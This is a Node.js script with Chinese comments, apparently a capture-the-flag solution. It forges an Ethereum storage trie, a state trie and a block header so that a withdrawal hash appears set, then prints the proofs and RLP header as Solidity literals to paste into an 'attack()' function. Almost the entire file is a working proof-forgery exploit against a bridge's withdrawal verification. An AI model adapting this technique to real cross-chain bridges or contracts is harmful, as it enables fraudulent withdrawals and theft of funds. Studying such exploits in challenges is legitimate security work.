const { RLP } = require('@ethereumjs/rlp');
const { Trie } = require('@ethereumjs/trie');
const createKeccakHash = require('keccak');

// === 配置常量 (必须与题目环境一致) ===
const CONFIG = {
    WITHDRAWAL_HASH: "0xea0924f7975e645253e5e038c9db487cad10ee0986cc3e8d71ad86252f17d503",
    L2_TARGET:       "0x4242424242424242424242424242424242424242",
    PREV_HASH:       "0xed20f024a9b5b75b1dd37fe6c96b829ed766d78103b3ab8f442f3b2ebbc557b9",
    PREV_NUM:        60806040,
    PREV_TIME:       1606824023
};

// === 辅助工具 ===
const k256 = (x) => createKeccakHash('keccak256').update(x).digest();
const toBuf = (val) => {
    if (Buffer.isBuffer(val)) return val;
    if (typeof val === 'string') return Buffer.from(val.startsWith('0x') ? val.slice(2) : val, val.startsWith('0x') ? 'hex' : 'utf8');
    if (typeof val === 'number') {
        if (val === 0) return Buffer.alloc(0);
        let hex = val.toString(16);
        return Buffer.from((hex.length % 2 ? '0' : '') + hex, 'hex');
    }
    throw new Error('Invalid type');
};

async function main() {
    try {
        console.log("Generating payload...\n");

        // 1. Storage Trie: 证明 WITHDRAWAL_HASH 的值是 0x01
        // ------------------------------------------------------------------
        const storageTrie = new Trie({ useKeyHashing: true });
        const storageKey = toBuf(CONFIG.WITHDRAWAL_HASH);
        await storageTrie.put(storageKey, RLP.encode(toBuf("0x01")));

        const storageRoot = storageTrie.root();
        const storageProof = RLP.encode(await storageTrie.createProof(storageKey));

        // 2. Account State: 构建账户，把 storageRoot 塞进去
        // ------------------------------------------------------------------
        // 结构: [nonce, balance, storageRoot, codeHash]
        const accountData = [0, 0, storageRoot, k256(Buffer.from(''))];
        const accountRlp = RLP.encode(accountData);

        // 3. State Trie: 证明 L2_TARGET 的状态是上面的 Account
        // ------------------------------------------------------------------
        const stateTrie = new Trie({ useKeyHashing: true });
        const targetAddr = toBuf(CONFIG.L2_TARGET);
        await stateTrie.put(targetAddr, accountRlp);

        const stateRoot = stateTrie.root(); // <--- 这个 Root 包含了所有的伪造信息
        const stateProof = RLP.encode(await stateTrie.createProof(targetAddr));

        // 4. Block Header: 构建区块头，把 stateRoot 塞进去
        // ------------------------------------------------------------------
        // 标准以太坊区块头 (15个字段)，stateRoot 在第 4 位 (index 3)
        const headerData = [
            toBuf(CONFIG.PREV_HASH),                                    // parentHash
            toBuf("0x1dcc4de8dec75d7aab85b567b6ccd41ad312451b948a7413f0a142fd40d49347"), // ommersHash
            toBuf("0x0000000000000000000000000000000000000000"),        // miner
            stateRoot,                                                  // stateRoot (关键!)
            toBuf("0xc5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470"), // txRoot
            toBuf("0xc5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470"), // receiptsRoot
            toBuf("0x0000000000000000"),                                // bloom (简化)
            toBuf(1),                                                   // difficulty
            toBuf(CONFIG.PREV_NUM + 1),                                 // number
            toBuf(30000000),                                            // gasLimit
            toBuf(0),                                                   // gasUsed
            toBuf(CONFIG.PREV_TIME + 100),                              // timestamp
            toBuf("0x"),                                                // extraData
            toBuf("0x0000000000000000000000000000000000000000000000000000000000000000"), // mixHash
            toBuf("0x0000000000000000")                                 // nonce
        ];
        const rlpHeader = RLP.encode(headerData);

        // === 输出可以直接复制到 Solidity 的代码 ===
        const p = (uint8array) => `hex"${Buffer.from(uint8array).toString('hex')}"`;

        console.log("// [Solidity] Copy into attack():");
        console.log(`proofs.stateTrieProof = ${p(stateProof)};`);
        console.log(`proofs.storageTrieProof = ${p(storageProof)};`);
        console.log(`proofs.accountStateRlp = ${p(accountRlp)};`);
        console.log("\n// [Solidity] Copy into onMessageReceived():");
        console.log(`bytes memory rlpHeader = ${p(rlpHeader)};`);

    } catch (e) {
        console.error(e);
    }
}

main();
